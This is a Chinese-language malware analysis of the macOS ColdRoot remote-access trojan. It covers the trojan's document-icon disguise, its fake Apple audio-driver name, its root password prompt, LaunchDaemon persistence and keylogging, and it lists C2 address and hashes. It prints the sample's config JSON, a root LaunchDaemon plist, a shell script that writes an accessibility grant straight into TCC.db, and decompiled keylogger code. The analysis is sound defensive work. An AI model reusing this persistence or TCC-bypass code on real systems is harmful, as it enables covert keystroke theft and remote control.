# [事件] OSX.ColdRoot伪装苹果音频驱动顶着普通文档图标诱导输入系统密码并直改TCC数据库自授辅助功能监听键盘案

* **攻击类型**：高危权限诱导 · 标准文档图标视觉伪装 + 仿冒苹果系统组件包名 + 系统提权弹窗诱骗与直改 `TCC.db` 自授辅助功能全量键盘记录木马（OSX/Coldroot RAT）
* **活跃时间与地区**：2016 年源码首次在 GitHub 公开（作者评论称售卖版发布于 2017 年 1 月 1 日），2018 年 1 月初首次上传 VirusTotal、2018 年 2 月由 Objective-See 披露实样 · 全球范围 · 上传至 VirusTotal 时创下 **0/60**（所有反病毒引擎零检出）且无 Apple XProtect 特征拦截
* **涉事软件与样本**：
  * **伪装应用包**：`com.apple.audio.driver.app`（VirusTotal 提交名 `com.apple.audio.driver2.app`，无开发者签名，采用标准 macOS 空白文档图标伪装，UPX 3.09 加壳的 Free Pascal 跨平台远控二进制）
  * **恶意家族**：`OSX/Coldroot`（作者署名 `Coldzer0` / `Skype:Coldzer01`，交叉编译自 Free Pascal Compiler 3.1.1 / Typhon LCL 5.7）
  * **C2 服务器与通信配置**：`45.77.49.118:80`（通过包内明文 JSON 配置文件 `Contents/MacOS/conx.wol` 指定，受害者标识 `"VN": "Mac_Vic"`、日志名 `"LN": "adobe_logs.log"`）
  * **高危权限与持久化路径**：诱骗管理员凭据调用 `AuthorizationExecuteWithPrivileges` 获取 `root` 权限；驻留路径 `/private/var/tmp/com.apple.audio.driver.app`、`/Library/LaunchDaemons/com.apple.audio.driver.plist`、`/private/var/tmp/runme.sh`；直接篡改 `/private/var/db/.AccessibilityAPIEnabled` 与 `/Library/Application Support/com.apple.TCC/TCC.db` 获取 `kTCCServiceAccessibility` 辅助功能权限
  * **样本哈希**：
    * SHA-256：`c20980d3971923a0795662420063528a43dd533d07565eb4639ee8c0ccb77fdf`（`com.apple.audio.driver2.app`）
    * SHA-1：`7e60c8ae77e20fbd7699187d0baf9ed0477e72f3`（Check Point 百科归档样本）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：文档图标视觉伪装与苹果系统包名混杂投递

* **行为序列与强迫交互**：
  1. 攻击者将跨平台远控 `Coldroot` 编译为 Mach-O i386 可执行文件并经过 UPX 3.09 加壳压缩，打包成名为 `com.apple.audio.driver.app` 的无签名应用包，刻意在包名上冒充苹果官方音频驱动组件。
  2. 为诱骗受害者在 Finder 中毫无防备地双击打开，攻击者将应用主图标替换为 macOS 标准“文本文档”图标（document icon），使受害者误以为自己即将打开的是一份普通文档而非可执行程序。
  3. 该样本在 2018 年 1 月初上传至 VirusTotal 时，全部 60 家安全引擎检测结果均为零检出（`0/60`），且 Apple 系统内置 XProtect 当时亦未下发对应拦截规则。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段外层投放邮件或网页话术（载体仅通过标准文档图标与 `com.apple.audio.driver.app` 文件名实施视觉与命名伪装）。

![阶段 1 实景（报告原图）：VirusTotal Intelligence 检索 TCC.db 命中 com.apple.audio.driver2.app 且显示 0/60 零检出记录](../../../../assets/report_screenshots/p1_perm/objective-see-org-bce2a03cc6_5232befd.png)

#### 阶段 2：双击即弹系统管理员认证窗口骗取 root 凭据

* **行为序列与强迫交互**：
  1. 受害者双击看似文档的 `com.apple.audio.driver.app` 后，屏幕上既没有打开任何文档，也没有展示正常的应用主界面，而是直接弹出 macOS 标准的系统身份验证窗口（由程序内部调用苹果 `AuthorizationExecuteWithPrivileges` 接口经 `/usr/libexec/security_authtrampoline` 触发），要求输入本机用户名与管理员密码。
  2. 一旦受害者输入凭据点击授权，应用在前台不产生任何后续可见反馈或窗口输出，整个过程高度隐蔽。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（系统原生提权认证弹窗）】**
> * 报告指出程序一经执行即刻向用户弹出标准操作系统身份验证提示框索取账户凭据（"displays a standard authentication prompt, requesting user credentials"），并在用户输完凭据后不再展示任何肉眼可见的操作界面。

#### 阶段 3：借 root 权限拷贝自驻留为系统级 LaunchDaemon

* **行为序列与强迫交互**：
  1. 程序启动后首先从应用包内 `Contents/MacOS/conx.wol` 读取明文 JSON 配置（包含 C2 地址 `45.77.49.118:80`、互斥体、日志文件名 `adobe_logs.log` 及键盘记录开关 `"KL": true`）。
  2. 在取得用户输入的管理员授权后，安装模块 `_INSTALLMEIN_$$_INSTALL` 以 `root`（`user: 0`）身份执行 `/bin/cp` 将整个应用包拷贝至 `/private/var/tmp/com.apple.audio.driver.app`。
  3. 随后将内嵌生成的 `com.apple.audio.driver.plist` 写入 `/Library/LaunchDaemons/`，设置 `RunAtLoad = true`、`KeepAlive = true` 及 `UserName = root`，并调用 `/bin/launchctl load` 立即拉起常驻守护进程，确保每次系统重启均自动以最高权限运行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：直改 TCC 数据库绕过授权弹窗自授辅助功能监听全局按键

* **行为序列与强迫交互**：
  1. 为绕过 macOS 正常申请辅助功能（Accessibility）权限时会向用户弹出的“希望控制您的电脑”敏感提示框，安装函数生成脚本 `/private/var/tmp/runme.sh` 并以 `root` 权限执行：先创建兼容旧版系统的 `/private/var/db/.AccessibilityAPIEnabled` 文件，再直接调用 `sqlite3` 向系统隐私数据库 `/Library/Application Support/com.apple.TCC/TCC.db` 插入 `kTCCServiceAccessibility` 授权记录，强行将 `com.apple.audio.driver` 设为已允许（`allowed = 1`）。（注：在启用 SIP 系统完整性保护的 macOS Sierra 及更高版本上直接写入 `TCC.db` 会受阻，但在未受 SIP 保护的旧版 OS X 上可直接静默生效。）
  2. 获得辅助功能与 `root` 权限后，键盘记录线程（`_KEYLOSER$_$TKEYLOGGERTHREAD`）调用 CoreGraphics `CGEventTapCreate` 注册全局按键监听回调，将受害者输入的网银账号、密码等所有敲击实时记录进伪装的 `adobe_logs.log` 文件。
  3. 主通信线程（`CONNECTIONTHREAD`）则采集主机架构、系统版本、用户名后回连 C2 `45.77.49.118:80`，在心跳包中持续回传用户当前活跃窗口名称（如 `Calculator`、`Safari`、`Terminal`），并按指令执行文件/目录管理、进程控制、文件上下传、远程桌面屏幕串流（`REMOTEDESKTOPTHREAD`）及关机操作。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 4 实景（报告原图）：Objective-See 技术幻灯片演示通过直接修改 TCC.db 绕过系统辅助功能授权弹窗的机制](../../../../assets/report_screenshots/p1_perm/objective-see-org-bce2a03cc6_b12702f0.png)

---

### 真实样本静态逆向与代码对抗特征

* **隐蔽配置与持久化模板特征**：
  * 包内配置文件 `com.apple.audio.driver.app/Contents/MacOS/conx.wol` 采用未加密明文 JSON 存储控守参数：

```json
{
  "PO": 80,
  "HO": "45.77.49.118",
  "MU": "CRHHrHQuw JOlybkgerD",
  "VN": "Mac_Vic",
  "LN": "adobe_logs.log",
  "KL": true,
  "RN": true,
  "PN": "com.apple.audio.driver"
}
```

  * 植入 `/Library/LaunchDaemons/com.apple.audio.driver.plist` 的守护进程配置：

```xml
<plist version="1.0">
<dict>
  <key>Label</key>
  <string>com.apple.audio.driver</string>
  <key>Program</key>
  <string>/private/var/tmp/com.apple.audio.driver.app/Contents/MacOS/com.apple.audio.driver</string>
  <key>ProgramArguments</key>
  <array>
      <string>/private/var/tmp/com.apple.audio.driver.app/Contents/MacOS/com.apple.audio.driver</string>
  </array>
  <key>KeepAlive</key>
  <true/>
  <key>RunAtLoad</key>
  <true/>
  <key>UserName</key>
  <string>root</string>
</dict>
```

* **直改 `TCC.db` 自授辅助功能权限脚本**：
  * 样本静态字符串及运行时释放的 `/private/var/tmp/runme.sh` 脚本内容：

```sh
#!/bin/sh
touch /private/var/db/.AccessibilityAPIEnabled &&
sqlite3 "/Library/Application Support/com.apple.TCC/TCC.db" "INSERT or
  REPLACE INTO access (service, client, client_type, allowed, prompt_count)
  VALUES ('kTCCServiceAccessibility', 'com.apple.audio.driver', 0, 1, 0);"
```

* **CoreGraphics 全局键盘记录与 Pascal 编译指纹**：
  * 经 `upx -d` 解壳后可见 `FPC_SYSTEMMAIN` / `PASCALMAIN` 与 `FPC 3.1.1 [2016/04/09] for i386 - Darwin`、`TLazWriterTiff - Typhon LCL: 5.7` 特征及作者调试字符串 `"Coded By Coldzer0 / Skype:Coldzer01 "`。
  * 键盘记录模块 `sub_6a950` 通过 `CGEventTapCreate` 注入当前 RunLoop 实现全局按键捕获：

```c
int sub_6a950(int arg0, int arg1, int arg2, int arg3, int arg4) {
  eax = CGEventTapCreate(0x1, 0x0, 0x0, 0x1c00, 0x0, sub_6a3d0);
  if (eax != 0x0) {
    CFRunLoopAddSource(CFRunLoopGetCurrent(),
      CFMachPortCreateRunLoopSource(**_kCFAllocatorDefault, var_4, 0x0), **_kCFRunLoopCommonModes);
    CGEventTapEnable(0x1, 0x1);
    CFRunLoopRun();
  }
  return eax;
}
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Tearing Apart the Undetected (OSX)Coldroot RAT - Objective-See](https://objective-see.org/blog/blog_0x2A.html)
  * [macOS Malware Encyclopedia: Coldroot Document Icon Lure and TCC.db Modification](https://macos.checkpoint.com/category/Trojan.html)
